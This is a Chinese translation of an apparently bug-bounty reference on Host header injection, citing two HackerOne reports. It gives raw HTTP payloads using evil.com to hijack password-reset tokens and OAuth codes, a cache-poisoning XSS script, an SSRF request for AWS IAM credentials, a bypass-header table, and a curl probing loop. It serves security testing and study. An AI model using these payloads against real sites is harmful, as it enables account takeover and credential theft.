> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-host-header.md](../../disclosed-reports/hunt-host-header.md)

# 已公开披露报告：Host 头注入

基于公开漏洞赏金报告构建的模式库。**下文引用的 2 个**是可点击、经内容核实的；其余模式是来自公开披露的操作者知识。该技能的 `report_count` 此前在没有支撑语料库的情况下被断言，现按本目录 README 中的约定，与实际引用的内容（2）核对一致。Host 头注入在公开 H1 披露中很少：大多数写作最终落入 Web 缓存投毒或重置投毒报告，归类在别处，因此引用数量有意保持很小。

---

## 引用的公开示例

### Host 头被反射到绝对 URL 和缓存键中

- **来源：** 一个支付站点上的 Host 头投毒缺陷让攻击者强制 301 到自己主机的地址并污染浏览器的 DNS 缓存，导致之后对真实域的所有请求都发往攻击者（<https://hackerone.com/reports/158482>）；一个更简单的注入将任意 `Host` 值直接反射进响应（<https://hackerone.com/reports/221908>）。
- **模式形态：** 应用根据请求的 `Host` 构造绝对 URL：重定向目标、密码重置链接、canonical 标签、资产主机和缓存键。没有任何机制校验 Host 属于本站，因此该值流入 `Location` 头、邮件正文或缓存页面。
- **关键技巧：** 发送 `Host: attacker.example`，读取响应中的每个绝对 URL、`Location` 头以及该请求触发的任何邮件。对代理终止的情形，用 `X-Forwarded-Host`、`X-Forwarded-Server` 和 `X-Original-URL` 重复测试，并检查响应是否被缓存（被投毒的缓存会命中每一位用户，而不只是发送头的那个用户）。
- **为何重要：** 重置链接变体只需受害者点击一次即可账户接管，缓存变体则在条目过期前对所有访问者持续生效。

## 模式 1：密码重置投毒 → ATO（High，$4,500）

**端点：** `POST /forgot-password`

**请求：**

```http
POST /forgot-password HTTP/1.1
Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=victim@company.com
```

**受害者收到的邮件：**

```
Reset your password: https://evil.com/reset?token=abc123def456
```

**影响：** 令牌在 evil.com 被截获 → 可对任意账户实现完全 ATO。

---

## 模式 2：X-Forwarded-Host 绕过（High，$3,500）

**场景：** 反向代理规范化 Host 头，但应用信任 X-Forwarded-Host。

**请求：**

```http
POST /forgot-password HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=victim@company.com
```

**根因：** Django/Rails/Express 使用 `request.get_host()`，当 `USE_X_FORWARDED_HOST = True` 时它首先检查 `HTTP_X_FORWARDED_HOST`。

---

## 模式 3：Host 头 → Web 缓存投毒 → 大规模 XSS（High，$6,000）

**端点：** `GET /`（可缓存，CDN 前置）

**投毒请求：**

```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com"><script>alert(document.domain)</script>
```

**易受影响的响应（被缓存）：**

```html
<link rel="canonical" href="https://evil.com"><script>alert(document.domain)</script>/"/>
```

**被 CDN 缓存 → 在缓存 TTL 期间提供给所有用户。**

---

## 模式 4：Host 头 SSRF → AWS 元数据（Critical，$12,000）

**配置：** 目标处的内部正向代理依据 Host 头进行路由。

**攻击：**

```http
GET /latest/meta-data/iam/security-credentials/ HTTP/1.1
Host: 169.254.169.254
X-Forwarded-For: 127.0.0.1
```

**响应：** AWS IAM 临时凭据（AccessKeyId、SecretAccessKey、Token）

**影响：** 云基础设施被攻陷。

---

## 模式 5：OAuth 回调构造中的 Host 头（Critical，$9,000）

**OAuth 流程：** 应用使用 `request.host` 动态构造 redirect_uri。

**攻击请求：**

```http
GET /oauth/authorize?response_type=code&client_id=app HTTP/1.1
Host: evil.com
```

**向 IdP 注册的重定向：** `https://evil.com/oauth/callback?code=AUTH_CODE`

**影响：** 授权码被投递给攻击者 → 完全 ATO。

---

## 模式 6：邮件模板中的 Host 头（Medium，$1,200）

**端点：** 邮箱验证、邀请邮件、通知邮件。

**任何包含使用 Host 头的链接的邮件**都可能被投毒。

```
Welcome to target.com!
Verify your email: https://evil.com/verify?token=TOKEN
```

**前提：** 攻击者使用自己控制的邮箱注册，触发向受害者发送邮件。

---

## 绕过变体

| 头                          | 生效条件                                       |
| --------------------------- | ---------------------------------------------- |
| `X-Forwarded-Host`          | 位于反向代理之后（nginx、HAProxy、Cloudflare） |
| `X-Host`                    | 自定义框架解析                                 |
| `X-Forwarded-Server`        | HAProxy 信任                                   |
| `X-HTTP-Host-Override`      | 旧版中间件                                     |
| `Host: target.com:evil.com` | 端口解析混淆                                   |
| `Forwarded: host=evil.com`  | 符合 RFC 7239 的代理                           |
| `X-Original-URL: /`         | ASP.NET URL 重写                               |
| `X-Rewrite-URL: /`          | Apache mod_rewrite                             |

---

## 工具参考

```bash
# Test all headers
for H in "X-Forwarded-Host" "X-Host" "X-Forwarded-Server" "X-HTTP-Host-Override"; do
  echo "=== $H ==="
  curl -s -I "https://target.com/forgot-password" \
    -H "$H: evil.com" | grep -i "location\|set-cookie"
done

# Param Miner (Burp Extension) — automatic header injection fuzzing
# Check Burp Suite → Extender → BApp Store → Param Miner
```
